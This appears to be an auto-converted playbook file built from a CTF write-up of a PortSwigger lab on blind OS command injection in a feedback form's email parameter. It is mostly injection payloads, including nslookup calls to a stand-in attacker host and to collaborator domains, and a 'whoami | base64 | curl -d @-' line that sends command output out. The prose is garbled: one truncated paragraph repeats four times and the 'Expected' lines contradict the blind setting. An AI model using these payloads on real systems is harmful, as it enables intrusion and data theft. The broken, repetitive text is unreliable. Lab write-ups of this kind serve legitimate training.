---
id: challenge-blind-os-command-injection-with-out-of-band-interaction-05e806
name: Blind OS command injection with out-of-band interaction
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind OS command injection with out-of-band data exfiltration! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [blind os command injection with out-of-band interaction, command_injection, unknown, blind, command, injection, out-of-band, interaction]
tools: [burpsuite, curl, nslookup]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-e5e507674722
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Blind OS command injection with out-of-band interaction

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-e5e507674722.json` (`TECH-81CAA8CA00B42B87`)
**Source validation:** `imported`

## When to use

- Blind OS command injection with out-of-band interaction
- command_injection
- Unknown

## Steps

### 1. Exploition

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
|| id%0a
```

**Expected:** output of our command in the response.

### 2. Exploition (command 2)

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
& nslookup kgji2ohoyw.web-attacker.com &
```

**Expected:** output of our command in the response.

### 3. Exploition (command 3)

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
|| nslookup mlbzz36dwstcsyzbzens1q48lzrtfj38.oastify.com%0a
```

**Expected:** output of our command in the response.

### 4. Exploitation (command 3)

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
|| nslookup wyy9cdjn926m58clco02e0hiy945svgk.oastify.com%0a
```

**Expected:** wwwuser.kgji2ohoyw.web-attacker.com ... || whoami | base64 | curl -d @- wyy9cdjn926m58clco02e0hiy945svgk.oastify.com%0a ... peter-yFl51e

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
